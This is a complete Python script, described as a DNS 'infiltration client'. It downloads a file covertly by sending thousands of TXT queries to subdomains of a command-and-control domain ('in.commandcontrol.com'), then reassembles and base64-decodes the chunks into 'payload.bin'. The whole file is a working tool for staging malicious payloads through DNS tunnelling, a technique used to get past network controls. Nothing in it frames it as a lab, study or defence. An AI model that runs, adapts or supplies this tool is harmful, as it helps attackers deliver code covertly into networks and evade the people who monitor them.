#!/usr/bin/env python3
"""
Async DNS data infiltration client.

Fires all chunk queries at once over a single UDP socket and reassembles
responses in order using the chunk index embedded in the qname
(e.g. "42.in.commandcontrol.com" → chunk 42).

Handles out-of-order arrival, retries lost packets, and reports progress.
"""

import base64
import select
import socket
import struct
import sys
import time

# ---------------------------------------------------------------------------
# Minimal DNS helpers (no external deps — runs on bare Alpine with python3)
# ---------------------------------------------------------------------------

def build_query(name, qtype=16, qid=0):
    """Build a raw DNS query packet. qtype 16 = TXT."""
    # Header: ID, flags (RD=1), QDCOUNT=1
    header = struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 0)
    # Question: encoded name + QTYPE + QCLASS
    parts = name.encode().split(b".")
    qname = b"".join(bytes([len(p)]) + p for p in parts) + b"\x00"
    question = qname + struct.pack("!HH", qtype, 1)  # IN class
    return header + question


def _read_name(data, pos):
    """Read a DNS name handling compression pointers. Returns (name, new_pos)."""
    labels = []
    jumped = False
    end_pos = None
    while True:
        if pos >= len(data):
            break
        b = data[pos]
        if b == 0:
            pos += 1
            break
        if (b & 0xC0) == 0xC0:
            if not jumped:
                end_pos = pos + 2
            ptr = struct.unpack("!H", data[pos : pos + 2])[0] & 0x3FFF
            pos = ptr
            jumped = True
        else:
            pos += 1
            labels.append(data[pos : pos + b].decode())
            pos += b
    return ".".join(labels), (end_pos if end_pos is not None else pos)


def parse_txt_response(data):
    """Extract (qname, first TXT string) from a DNS response.

    Returns None on malformed or empty responses so the caller can skip them.
    """
    if len(data) < 12:
        return None

    # Header: check ANCOUNT > 0
    ancount = struct.unpack("!H", data[6:8])[0]
    if ancount == 0:
        return None

    # Parse qname from the question section
    qname, pos = _read_name(data, 12)
    pos += 4  # skip QTYPE + QCLASS

    # Answer section — read the answer name (usually a compression pointer)
    if pos >= len(data):
        return None
    _, pos = _read_name(data, pos)

    # TYPE(2) + CLASS(2) + TTL(4) + RDLENGTH(2)
    if pos + 10 > len(data):
        return None
    pos += 2 + 2 + 4
    rdlength = struct.unpack("!H", data[pos : pos + 2])[0]
    pos += 2

    # TXT RDATA: one or more <length><string> segments
    txt = b""
    end = min(pos + rdlength, len(data))
    while pos < end:
        slen = data[pos]
        pos += 1
        txt += data[pos : pos + slen]
        pos += slen

    return qname, txt.decode()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    subdomain = sys.argv[1] if len(sys.argv) > 1 else "in.commandcontrol.com"
    output = sys.argv[2] if len(sys.argv) > 2 else "payload.bin"
    server = sys.argv[3] if len(sys.argv) > 3 else None  # auto-resolve

    # Resolve the DNS server from /etc/resolv.conf if not given
    if server is None:
        with open("/etc/resolv.conf") as f:
            for line in f:
                if line.startswith("nameserver"):
                    server = line.split()[1]
                    break
    if server is None:
        print("Error: no DNS server found")
        sys.exit(1)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    dest = (server, 53)

    # --- Step 1: get total chunk count ---
    sock.sendto(build_query(f"count.{subdomain}", qid=65535), dest)
    ready, _, _ = select.select([sock], [], [], 5)
    if not ready:
        print("Error: count query timed out")
        sys.exit(1)
    data, _ = sock.recvfrom(4096)
    result = parse_txt_response(data)
    if result is None:
        print("Error: malformed count response")
        sys.exit(1)
    total = int(result[1])
    print(f"Total chunks: {total}")

    # --- Step 2: fire all queries with windowed flow control ---
    # Send in bursts with brief pauses to avoid flooding the socket buffer
    BURST = 500
    start = time.time()
    for i in range(total):
        sock.sendto(build_query(f"{i}.{subdomain}", qid=i % 65536), dest)
        if (i + 1) % BURST == 0:
            time.sleep(0.001)  # yield to let the kernel flush

    send_elapsed = time.time() - start
    print(f"Sent {total} queries in {send_elapsed:.2f}s")

    # --- Step 3: collect responses as they arrive (out-of-order OK) ---
    chunks = {}
    retries = {}
    max_retries = 5
    timeout = 10.0
    last_progress = time.time()

    while len(chunks) < total:
        remaining = timeout - (time.time() - last_progress)
        if remaining <= 0:
            # Retry missing chunks
            missing = [i for i in range(total) if i not in chunks]
            retryable = [i for i in missing if retries.get(i, 0) < max_retries]
            if not retryable:
                print(f"Error: {len(missing)} chunks lost after {max_retries} retries")
                sys.exit(1)
            print(f"Retrying {len(retryable)} missing chunks...")
            for i in retryable:
                sock.sendto(build_query(f"{i}.{subdomain}", qid=i % 65536), dest)
                retries[i] = retries.get(i, 0) + 1
                if retries[i] % BURST == 0:
                    time.sleep(0.001)
            last_progress = time.time()
            continue

        ready, _, _ = select.select([sock], [], [], min(remaining, 0.5))
        if ready:
            # Drain all available packets in one go
            while True:
                try:
                    data, _ = sock.recvfrom(4096)
                except BlockingIOError:
                    break
                result = parse_txt_response(data)
                if result is None:
                    continue  # skip malformed responses
                qname, txt = result
                prefix = qname.split(".")[0]
                if prefix.isdigit():
                    idx = int(prefix)
                    if idx not in chunks:
                        chunks[idx] = txt
                        last_progress = time.time()
                        done = len(chunks)
                        if done % 1000 == 0 or done == total:
                            elapsed = time.time() - start
                            print(f"  {done}/{total}  ({elapsed:.2f}s)")

    elapsed = time.time() - start

    # --- Step 4: reassemble in order and decode ---
    ordered = "".join(chunks[i] for i in range(total))
    payload = base64.b64decode(ordered)

    with open(output, "wb") as f:
        f.write(payload)

    print(f"\nFile size: {len(payload)} bytes")
    print(f"Time: {elapsed:.2f}s")
    print(f"Throughput: {len(payload)/elapsed:.0f} B/s ({len(payload)/elapsed/1024:.1f} KB/s)")
    print(f"Chunks received out of order: responded to by qname, not arrival order")
    print(f"Data written to {output}")


if __name__ == "__main__":
    main()
